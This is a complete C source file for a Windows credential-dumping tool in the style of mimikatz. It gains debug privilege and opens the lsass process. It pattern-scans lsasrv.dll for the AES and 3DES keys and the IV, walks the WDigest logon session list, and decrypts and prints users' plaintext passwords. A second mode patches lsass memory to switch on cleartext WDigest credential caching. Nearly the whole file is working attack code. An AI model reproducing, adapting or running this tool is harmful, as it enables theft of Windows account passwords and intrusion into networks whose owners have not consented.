
#define WIN32_NO_STATUS
#define SECURITY_WIN32
#include <windows.h>
#include <psapi.h>
#include <ntsecapi.h>
#include <sspi.h>
#include <sddl.h>
#include <wincred.h>
#include <ntsecpkg.h>
#include <stdio.h>
#include <bcrypt.h>
#include <ntstatus.h>
#include <tlhelp32.h>

#pragma commnet (lib,"ntdll.lib")
#pragma comment (lib,"BCrypt.lib")

typedef  NTSTATUS(*pfnRtlGetVersion)(PRTL_OSVERSIONINFOW lpVersionInformation);


typedef struct _KIWI_WDIGEST_LIST_ENTRY {
	struct _KIWI_WDIGEST_LIST_ENTRY* Flink;
	struct _KIWI_WDIGEST_LIST_ENTRY* Blink;
	ULONG	UsageCount;
	struct _KIWI_WDIGEST_LIST_ENTRY* This;
	LUID LocallyUniqueIdentifier;

	UNICODE_STRING UserName; // 0x30
	UNICODE_STRING Domaine;  // 0x40
	UNICODE_STRING Password; // 0x50
} KIWI_WDIGEST_LIST_ENTRY, * PKIWI_WDIGEST_LIST_ENTRY;

typedef struct _KIWI_HARD_KEY {
	ULONG cbSecret;
	BYTE data[60]; // etc...
} KIWI_HARD_KEY, * PKIWI_HARD_KEY;

typedef struct _KIWI_BCRYPT_KEY81 {
	ULONG size;
	ULONG tag;	// 'MSSK'
	ULONG type;
	ULONG unk0;
	ULONG unk1;
	ULONG unk2;
	ULONG unk3;
	ULONG unk4;
	PVOID unk5;	// before, align in x64
	ULONG unk6;
	ULONG unk7;
	ULONG unk8;
	ULONG unk9;
	KIWI_HARD_KEY hardkey;
} KIWI_BCRYPT_KEY81, * PKIWI_BCRYPT_KEY81;

typedef struct _KIWI_BCRYPT_HANDLE_KEY {
	ULONG size;
	ULONG tag;	// 'UUUR'
	PVOID hAlgorithm;
	PKIWI_BCRYPT_KEY81 key;
	PVOID unk0;
} KIWI_BCRYPT_HANDLE_KEY, * PKIWI_BCRYPT_HANDLE_KEY;

DWORD g_Os;
PVOID g_Lsass_lsasrv;
PVOID g_Lsass_wdigest;
PVOID g_Lsass_module;

// Pattern
//rax, [rbp - 20h]
//r9d, dword ptr[rbp - 2Ch]
//lea     rdx, [lsasrv!h3DesKey(00007ff9`27ad6680)]
unsigned char desKeyPattern[] = { 0x48, 0x8D, 0x45, 0xE0, 0x44, 0x8B, 0x4D ,0xD4 ,0x48 ,0x8D ,0x15 };//, 0x4C, 0xBF, 0x13, 0x00 };


//and dword ptr[rsp + 30h], 0
//lea     rax, [rbp - 20h]
//mov     r9d, dword ptr[rbp - 28h]
//lea     rdx, [lsasrv!hAesKey(00007ff9`27ad6678)]
unsigned char aesKeyPattern[] = { 0x83, 0x64, 0x24, 0x30, 0x00, 0x48, 0x8D, 0x45, 0xE0,  0x44, 0x8B, 0x4D, 0xD8,  0x48, 0x8D, 0x15 };// 0xDB, 0xBE, 0x13, 0x00 };


//lea     r9d, [rsi - 0Eh]
//mov     r8d, esi
//lea     rdx, [lsasrv!InitializationVector(00007ff9`27ad6668)]
unsigned char initVectorPattern[] = { 0x44, 0x8D, 0x4E, 0xF2,  0x44, 0x8B, 0xC6,  0x48, 0x8D, 0x15 };//, 0x98, 0xBE, 0x13, 0x00 };


// test    dword ptr [rdi+50h], 800h
// jne	   ...
// cmp     cs:g_fParameter_UseLogonCredential, ebx
unsigned char g_fParameter_UseLogonCredentialPattern[] = { 0xf7, 0x47, 0x50, 0x00, 0x08, 0x00, 0x00, 0x0f, 0x85 };


// .text:000000018001A47A                lea     rcx, ?l_LogSessList@@3U_LIST_ENTRY@@A ; _LIST_ENTRY l_LogSessList
//.text:000000018001A481                 cmp     rbx, rcx
//.text:000000018001A484                 jz      short loc_18001A4A3

unsigned char l_LogSessListPatternWin10[] = { 0x48, 0x3b, 0xd9, 0x74 };

//.text:0000000180028DEE                 lea     rcx, ? l_LogSessList@@3U_LIST_ENTRY@@A; _LIST_ENTRY l_LogSessList
//.text:0000000180028DF5                 lea     rbx, [r14 + 4]
//.text:0000000180028DF9                 cmp     rsi, rcx
//.text:0000000180028DFC                 jz      short loc_180028E1B
unsigned char l_LogSessListPatternWin11[] = { 0x49, 0x8d, 0x5e, 0x04,0x48,0x3b,0xf1,0x74 };


#define IV_OFFSET 61
#define DES_OFFSET -73
#define AES_OFFSET 16

#define USERNAME_OFFSET 0x30
#define HOSTNAME_OFFSET 0x40
#define PASSWORD_OFFSET 0x50

//* End structs and offsets *//

// Holds extracted InitializationVector
unsigned char gInitializationVector[16];

// Holds extracted 3DES key
unsigned char gDesKey[24];

// Holds extracted AES key
unsigned char gAesKey[16];

VOID EnumLsassModule(HANDLE hLsass)
{
	HMODULE lsassDll[1024];
	DWORD bytesReturned;
	char modName[MAX_PATH];
	// Enumerate all loaded modules within lsass process
	if (EnumProcessModules(hLsass, lsassDll, sizeof(lsassDll), &bytesReturned)) {

		// For each DLL address, get its name so we can find what we are looking for
		for (int i = 0; i < bytesReturned / sizeof(HMODULE); i++) {
			GetModuleFileNameExA(hLsass, lsassDll[i], modName, sizeof(modName));

			// Find DLL's we want to hunt for signatures within
			if (strstr(modName, "lsass.exe") != (char*)0) {
				g_Lsass_module = lsassDll[i];
			}
			else if (strstr(modName, "wdigest.DLL") != (char*)0) {
				g_Lsass_wdigest = (char*)lsassDll[i];
			}
			else if (strstr(modName, "lsasrv.dll") != (char*)0) {
				g_Lsass_lsasrv = (char*)lsassDll[i];
			}
		}
	}
}
// Decrypt wdigest cached credentials using AES or 3Des 
ULONG DecryptCredentials(char* encrypedPass, DWORD encryptedPassLen, unsigned char* decryptedPass, ULONG decryptedPassLen) {
	BCRYPT_ALG_HANDLE hProvider, hDesProvider;
	BCRYPT_KEY_HANDLE hAes, hDes;
	ULONG result;
	NTSTATUS status;
	unsigned char initializationVector[16];

	// Same IV used for each cred, so we need to work on a local copy as this is updated
	// each time by BCryptDecrypt
	memcpy(initializationVector, gInitializationVector, sizeof(gInitializationVector));

	if (encryptedPassLen % 8) {
		// If suited to AES, lsasrv uses AES in CFB mode
		BCryptOpenAlgorithmProvider(&hProvider, BCRYPT_AES_ALGORITHM, NULL, 0);
		BCryptSetProperty(hProvider, BCRYPT_CHAINING_MODE, (PBYTE)BCRYPT_CHAIN_MODE_CFB, sizeof(BCRYPT_CHAIN_MODE_CFB), 0);
		BCryptGenerateSymmetricKey(hProvider, &hAes, NULL, 0, gAesKey, sizeof(gAesKey), 0);
		status = BCryptDecrypt(hAes, (PUCHAR)encrypedPass, encryptedPassLen, 0, initializationVector, sizeof(gInitializationVector), decryptedPass, decryptedPassLen, &result, 0);
		if (status != 0) {
			return 0;
		}
		return result;
	}
	else {
		// If suited to 3DES, lsasrv uses 3DES in CBC mode
		BCryptOpenAlgorithmProvider(&hDesProvider, BCRYPT_3DES_ALGORITHM, NULL, 0);
		BCryptSetProperty(hDesProvider, BCRYPT_CHAINING_MODE, (PBYTE)BCRYPT_CHAIN_MODE_CBC, sizeof(BCRYPT_CHAIN_MODE_CBC), 0);
		BCryptGenerateSymmetricKey(hDesProvider, &hDes, NULL, 0, gDesKey, sizeof(gDesKey), 0);
		status = BCryptDecrypt(hDes, (PUCHAR)encrypedPass, encryptedPassLen, 0, initializationVector, 8, decryptedPass, decryptedPassLen, &result, 0);
		if (status != 0) {
			return 0;
		}
		return result;
	}
}

// Read memory from LSASS process
SIZE_T ReadFromLsass(HANDLE hLsass, void* addr, void* memOut, int memOutLen)
{
	SIZE_T bytesRead = 0;

	memset(memOut, 0, memOutLen);
	ReadProcessMemory(hLsass, addr, memOut, memOutLen, &bytesRead);

	return bytesRead;
}

// Open a handle to the LSASS process
HANDLE GrabLsassHandle(int pid) {
	HANDLE procHandle = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ | PROCESS_VM_WRITE, FALSE, pid);
	return procHandle;
}

// Searches for a provided pattern in memory and returns the offset
DWORD SearchPattern(unsigned char* mem, unsigned char* signature, DWORD signatureLen) {
	ULONG offset = 0;

	// Hunt for signature locally to avoid a load of RPM calls
	for (int i = 0; i < 0x200000; i++) {
		if (*(unsigned char*)(mem + i) == signature[0] && *(unsigned char*)(mem + i + 1) == signature[1]) {
			if (memcmp(mem + i, signature, signatureLen) == 0) {
				// Found the signature
				offset = i;
				break;
			}
		}
	}

	return offset;
}


// Recoveres AES, 3DES and IV from lsass memory required to decrypt wdigest credentials
int FindKeys(HANDLE hLsass, char* lsasrvMem) {

	DWORD keySigOffset = 0;
	DWORD ivOffset = 0;
	DWORD desOffset = 0, aesOffset = 0;
	KIWI_BCRYPT_HANDLE_KEY h3DesKey, hAesKey;
	KIWI_BCRYPT_KEY81 extracted3DesKey, extractedAesKey;
	void* keyPointer = NULL;

	// Load lsasrv.dll locally to avoid multiple ReadProcessMemory calls into lsass
	unsigned char* lsasrvLocal = (unsigned char*)LoadLibraryW(L"lsasrv.dll");
	if (lsasrvLocal == (unsigned char*)0) {
		printf("[x] Error: Could not load lsasrv.dll locally\n");
		return 1;
	}
	printf("[*] Loaded lsasrv.dll locally at address %p\n", lsasrvLocal);

	// Search for AES/3Des/IV signature within lsasrv.dll and grab the offset

	// 1.3DESkey 
	keySigOffset = SearchPattern(lsasrvLocal, desKeyPattern, sizeof(desKeyPattern));
	if (keySigOffset == 0)
	{
		printf("[x] Error: Could not find offset to 3Des keys\n");
		return 1;
	}
	printf("[*] Found offset to 3Des at %d\n", keySigOffset);

	// Retrieve offset to h3DesKey address due to "lea reg, [h3DesKey]" instruction
	ReadFromLsass(hLsass, lsasrvMem + keySigOffset + sizeof(desKeyPattern), &desOffset, 4);
	printf("[*] h3DesKey offset found as %d\n", desOffset);

	// Retrieve pointer to h3DesKey which is actually a pointer to KIWI_BCRYPT_HANDLE_KEY struct
	ReadFromLsass(hLsass, lsasrvMem + keySigOffset + sizeof(desKeyPattern) + 4 + desOffset, &keyPointer, sizeof(char*));

	// Read the KIWI_BCRYPT_HANDLE_KEY struct from lsass
	ReadFromLsass(hLsass, keyPointer, &h3DesKey, sizeof(KIWI_BCRYPT_HANDLE_KEY));

	// Read in the 3DES key
	ReadFromLsass(hLsass, h3DesKey.key, &extracted3DesKey, sizeof(KIWI_BCRYPT_KEY81));

	printf("[*] 3Des Key recovered as:\n");
	printf("[*] ====[ Start ]====\n[*] ");

	memcpy(gDesKey, extracted3DesKey.hardkey.data, extracted3DesKey.hardkey.cbSecret);

	for (unsigned int i = 0; i < extracted3DesKey.hardkey.cbSecret; i++) {
		printf("%02x ", gDesKey[i]);
	}
	printf("\n[*] ====[ End ]===\n");


	// 2.AesKey
	keySigOffset = SearchPattern(lsasrvLocal, aesKeyPattern, sizeof(aesKeyPattern));
	if (keySigOffset == 0)
	{
		printf("[x] Error: Could not find offset to Aes keys\n");
		return 1;
	}
	printf("[*] Found offset to Aes at %d\n", keySigOffset);

	// Retrieve offset to hAesKey address due to "lea reg, [hAesKey]" instruction
	ReadFromLsass(hLsass, lsasrvMem + keySigOffset + sizeof(aesKeyPattern), &aesOffset, 4);

	// Retrieve pointer to h3DesKey which is actually a pointer to KIWI_BCRYPT_HANDLE_KEY struct
	ReadFromLsass(hLsass, lsasrvMem + keySigOffset + sizeof(aesKeyPattern) + 4 + aesOffset, &keyPointer, sizeof(char*));

	// Read the KIWI_BCRYPT_HANDLE_KEY struct from lsass
	ReadFromLsass(hLsass, keyPointer, &hAesKey, sizeof(KIWI_BCRYPT_HANDLE_KEY));

	// Read in AES key
	ReadFromLsass(hLsass, hAesKey.key, &extractedAesKey, sizeof(KIWI_BCRYPT_KEY81));

	printf("[*] Aes Key recovered as:\n");
	printf("[*] ====[ Start ]====\n[*] ");
	memcpy(gAesKey, extractedAesKey.hardkey.data, extractedAesKey.hardkey.cbSecret);
	for (unsigned int i = 0; i < extractedAesKey.hardkey.cbSecret; i++) {
		printf("%02x ", gAesKey[i]);
	}
	printf("\n[*] ====[ End ]===\n");


	// 3.Init Vector 
	keySigOffset = SearchPattern(lsasrvLocal, initVectorPattern, sizeof(initVectorPattern));
	if (keySigOffset == 0)
	{
		printf("[x] Error: Could not find offset to InitVector keys\n");
		return 1;
	}
	printf("[*] Found offset to InitVector at %d\n", keySigOffset);

	// Retrieve offset to InitializationVector address due to "lea reg, [InitializationVector]" instruction
	ReadFromLsass(hLsass, lsasrvMem + keySigOffset + sizeof(initVectorPattern), (char*)&ivOffset, 4);
	printf("[*] InitializationVector offset found as %d\n", ivOffset);

	// Read InitializationVector (16 bytes)
	ReadFromLsass(hLsass, lsasrvMem + keySigOffset + sizeof(initVectorPattern) + 4 + ivOffset, gInitializationVector, 16);

	printf("[*] InitializationVector recovered as:\n");
	printf("[*] ====[ Start ]====\n[*] ");
	for (int i = 0; i < 16; i++) {
		printf("%02x ", gInitializationVector[i]);
	}
	printf("\n[*] ====[ End ]===\n");

	return 0;
}

// Reads out a LSA_UNICODE_STRING from lsass address provided
UNICODE_STRING* ExtractUnicodeString(HANDLE hLsass, char* addr) {
	UNICODE_STRING* str;
	WORD* mem;

	str = (UNICODE_STRING*)LocalAlloc(LPTR, sizeof(UNICODE_STRING));

	// Read LSA_UNICODE_STRING from lsass memory
	ReadFromLsass(hLsass, addr, str, sizeof(UNICODE_STRING));

	mem = (WORD*)LocalAlloc(LPTR, str->MaximumLength);
	if (mem == (WORD*)0) {
		LocalFree(str);
		return NULL;
	}

	// Read the buffer contents for the LSA_UNICODE_STRING from lsass memory
	ReadFromLsass(hLsass, *(void**)((char*)str + 8), mem, str->MaximumLength);
	str->Buffer = (PWSTR)mem;
	return str;
}

// Free memory allocated within getUnicodeString
void FreeUnicodeString(UNICODE_STRING* unicode) {
	LocalFree(unicode->Buffer);
	LocalFree(unicode);
}

// Hunts through wdigest and extracts credentials to be decrypted
int FindCredentials(HANDLE hLsass, char* wdigestMem) {

	KIWI_WDIGEST_LIST_ENTRY entry;
	DWORD logSessListSigOffset, logSessListOffset;
	unsigned char* logSessListAddr;
	unsigned char* wdigestLocal;
	unsigned char* llCurrent, * llStart;
	unsigned char passDecrypted[1024];

	// Load wdigest.dll locally to avoid multiple ReadProcessMemory calls into lsass
	wdigestLocal = (unsigned char*)LoadLibraryW(L"wdigest.dll");
	if (wdigestLocal == NULL) {
		printf("[x] Error: Could not load wdigest.dll into local process\n");
		return 1;
	}

	printf("[*] Loaded wdigest.dll at address %p\n", wdigestLocal);

	// Search for l_LogSessList signature within wdigest.dll and grab the offset

	if (g_Os == 10)
	{
		logSessListSigOffset = SearchPattern(wdigestLocal, l_LogSessListPatternWin10, sizeof(l_LogSessListPatternWin10));
	}
	else
	{
		logSessListSigOffset = SearchPattern(wdigestLocal, l_LogSessListPatternWin11, sizeof(l_LogSessListPatternWin11));
	}


	if (logSessListSigOffset == 0)
	{
		printf("[x] Error: Could not find l_LogSessList signature\n");
		return 1;
	}

	printf("[*] l_LogSessList offset found as %d\n", logSessListSigOffset);


	// Read memory offset to l_LogSessList from a "lea reg, [l_LogSessList]" asm
	ReadFromLsass(hLsass, wdigestMem + logSessListSigOffset - 4, &logSessListOffset, sizeof(DWORD));

	// Read pointer at address to get the true memory location of l_LogSessList
	ReadFromLsass(hLsass, wdigestMem + logSessListSigOffset + logSessListOffset, &logSessListAddr, sizeof(char*));

	printf("[*] l_LogSessList found at address %p\n", logSessListAddr);
	printf("[*] Credentials incoming... (hopefully)\n\n");

	// Read first entry from linked list
	ReadFromLsass(hLsass, logSessListAddr, &entry, sizeof(KIWI_WDIGEST_LIST_ENTRY));

	llCurrent = (unsigned char*)entry.This;

	do {
		memset(&entry, 0, sizeof(entry));

		// Read entry from linked list
		ReadFromLsass(hLsass, llCurrent, &entry, sizeof(KIWI_WDIGEST_LIST_ENTRY));

		if (entry.UsageCount == 1) {

			UNICODE_STRING* username = ExtractUnicodeString(hLsass, (char*)llCurrent + USERNAME_OFFSET);
			UNICODE_STRING* hostname = ExtractUnicodeString(hLsass, (char*)llCurrent + HOSTNAME_OFFSET);
			UNICODE_STRING* password = ExtractUnicodeString(hLsass, (char*)llCurrent + PASSWORD_OFFSET);

			if (username != NULL && username->Length != 0) {
				printf("[-->] Username: %ls\n", username->Buffer);
			}
			else {
				printf("[-->] Username: [NULL]\n");
			}

			if (hostname != NULL && hostname->Length != 0) {
				printf("[-->] Hostname: %ls\n", hostname->Buffer);
			}
			else {
				printf("[-->] Hostname: [NULL]\n");
			}

			// Check if password is present
			if (password->Length != 0 && (password->Length % 2) == 0) {

				// Decrypt password using recovered AES/3Des keys and IV
				if (DecryptCredentials((char*)password->Buffer, password->MaximumLength, passDecrypted, sizeof(passDecrypted)) > 0) {
					printf("[-->] Password: %ls\n\n", passDecrypted);
				}

			}
			else {
				printf("[-->] Password: [NULL]\n\n");
			}

			FreeUnicodeString(username);
			FreeUnicodeString(hostname);
			FreeUnicodeString(password);
		}

		llCurrent = (unsigned char*)entry.Flink;
	} while (llCurrent != logSessListAddr);

	return 0;
}


// Searches for lsass.exe PID
int GetLsassPid() {

	PROCESSENTRY32 entry;
	entry.dwSize = sizeof(PROCESSENTRY32);

	HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, NULL);

	if (Process32FirstW(hSnapshot, &entry)) {
		while (Process32NextW(hSnapshot, &entry)) {
			if (wcscmp(entry.szExeFile, L"lsass.exe") == 0) {
				return entry.th32ProcessID;
			}
		}
	}

	CloseHandle(hSnapshot);
	return 0;
}

BOOL EnableDebugPrivilege(BOOL bEnable)
{

	BOOL fOK = FALSE;
	HANDLE hToken;
	if (OpenProcessToken((HANDLE)-1, TOKEN_ADJUST_PRIVILEGES, &hToken)) //打开进程访问令牌
	{
		TOKEN_PRIVILEGES tp;
		tp.PrivilegeCount = 1;
		LookupPrivilegeValueW(NULL, SE_DEBUG_NAME, &tp.Privileges[0].Luid);
		tp.Privileges[0].Attributes = bEnable ? SE_PRIVILEGE_ENABLED : 0;
		AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL);
		fOK = (GetLastError() == ERROR_SUCCESS);
		CloseHandle(hToken);
	}
	return fOK;
}

// Write memory to LSASS process
SIZE_T WriteToLsass(HANDLE hLsass, void* addr, void* memIn, int memInLen) {
	SIZE_T bytesWritten = 0;

	if (!WriteProcessMemory(hLsass, addr, memIn, memInLen, &bytesWritten) || memInLen != bytesWritten) {
		printf("[x] Error: WriteProcessMemory failed with error code %d\n", GetLastError());
		return 1;
	}
	return bytesWritten;
}


int ToggleWDigest(HANDLE hLsass) {
	unsigned char* ptr = 0;
	ULONG value = 1;
	int   i = 0;
	DWORD offset = 0;
	BYTE* pattern = 0;
	ptr = (unsigned char*)LoadLibraryW(L"wdigest.dll");

	if (!ptr) {
		printf("[x] Error: Could not load wdigest.dll into process\n");
		return 1;
	}

	printf("[*] Searching for g_fParameter_UseLogonCredential\n");
	pattern = ptr;

	for (int i = 0; i < 0x200000; i++)
	{
		if (*(pattern + i) == 0xf7 &&
			*(pattern + i + 1) == 0x47 &&
			*(pattern + i + 2) == 0x50 &&
			*(pattern + i + 3) == 0x00 &&
			*(pattern + i + 4) == 0x08 &&
			*(pattern + i + 5) == 0x00 &&
			*(pattern + i + 6) == 0x00 &&
			*(pattern + i + 7) == 0x0f &&
			*(pattern + i + 8) == 0x85 &&
			*(pattern + i + 0xd) == 0x39 && *(pattern + i + 0xe) == 0x1d && *(pattern + i + 0x13) == 0x8b)
		{
			offset = i;
			printf("[+] Found at offset: 0x%X\n", offset);
			break;
		}
	}


	if (offset == 0)
	{
		printf("[x] Error: Could not find signature in wdigest.dll\n");
		return 1;
	}


	PVOID useLogonCredentialAddr = (ULONG_PTR)g_Lsass_wdigest + offset + 0xF;
	ReadFromLsass(hLsass, useLogonCredentialAddr, &offset, sizeof(DWORD));

	printf("[*] g_fParameter_UseLogonCredential Offset %x \n", useLogonCredentialAddr);
	ptr = (ULONG_PTR)useLogonCredentialAddr + 0x4 + offset;


	printf("[*] Found g_fParameter_UseLogonCredential at %p\n", ptr);
	printf("[*] Toggling g_fParameter_UseLogonCredential to 1 in lsass.exe\n");

	// No need to check in lsass, as Windows ASLR loads at the same address across processes
	WriteToLsass(hLsass, ptr, &value, sizeof(value));

	printf("[*] Done... wdigest credential caching should now be on\n");
}


INT ReadCred()
{
	HANDLE hLsass;

	// Open up a PROCESS_QUERY_INFORMATION | PROCESS_VM_READ handle to lsass process
	hLsass = GrabLsassHandle(GetLsassPid());
	if (hLsass == INVALID_HANDLE_VALUE) {
		printf("[x] Error: Could not open handle to lsass process\n");
		return 1;
	}

	EnumLsassModule(hLsass);

	// Make sure we have all the DLLs that we require
	if (g_Lsass_module == NULL || g_Lsass_wdigest == NULL || g_Lsass_lsasrv == NULL) {
		printf("[x] Error: Could not find all DLL's in LSASS :(\n");
		return 1;
	}

	printf("[*] g_Lsass_module found at %p\n", g_Lsass_module);
	printf("[*] g_Lsass_wdigest found at %p\n", g_Lsass_wdigest);
	printf("[*] g_Lsass_lsasrv found at %p\n", g_Lsass_lsasrv);

	// Now we need to search through lsass for the AES, 3DES, and IV values
	if (FindKeys(hLsass, g_Lsass_lsasrv) != 0) {
		printf("[x] Error: Could not find keys in lsass\n");
		return 1;
	}

	// With keys extracted, we can extract credentials from memory
	if (FindCredentials(hLsass, g_Lsass_wdigest) != 0) {
		printf("[x] Error: Could not find credentials in lsass\n");
		return 1;
	}
}

VOID EnableUseLogonCredential()
{
	HANDLE hLsass;

	hLsass = GrabLsassHandle(GetLsassPid());
	if (hLsass == INVALID_HANDLE_VALUE) {
		printf("[x] Error: Could not open lsass.exe\n");
		return 1;
	}

	EnumLsassModule(hLsass);
	ToggleWDigest(hLsass);
}

VOID GetOsVersion()
{
	RTL_OSVERSIONINFOEXW osvi = { 0 };
	osvi.dwOSVersionInfoSize = sizeof(RTL_OSVERSIONINFOEXW);

	pfnRtlGetVersion RtlGetVersion = (pfnRtlGetVersion)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlGetVersion");
	if (RtlGetVersion((PRTL_OSVERSIONINFOW)&osvi) == 0)
	{

		// Win 11 
		if (osvi.dwMajorVersion == 10 && osvi.dwMinorVersion == 0 && osvi.dwBuildNumber >= 22000 && osvi.dwBuildNumber <= 26100)
		{
			g_Os = 11;
		}
		// win 10 Server 2016
		else if (osvi.dwMajorVersion == 10 && osvi.dwMinorVersion == 0)
		{
			g_Os = 10;
		}
		else
		{
			g_Os = 0;  // TODO :)
		}
		printf("[*] g_Os Value : %d\n", g_Os);
	}
}

int main(int argc, char** argv)
{

	if (argc < 2)
	{
		printf("[+]%s mode\n", argv[0]);
		printf("[+]	-> 1 Enable g_fParameter_UseLogonCredential\n");
		printf("[+]	-> 2 Read Cred From Lsass\n");
		return 2;
	}

	GetOsVersion();

	if (g_Os == 0)
	{
		printf("Not Support Os Version");
		return 1;
	}

	EnableDebugPrivilege(TRUE);

	if (atoi(argv[1]) == 1)
	{
		EnableUseLogonCredential();
	}
	else if (atoi(argv[1]) == 2)
	{
		ReadCred();
	}

	return 0;
}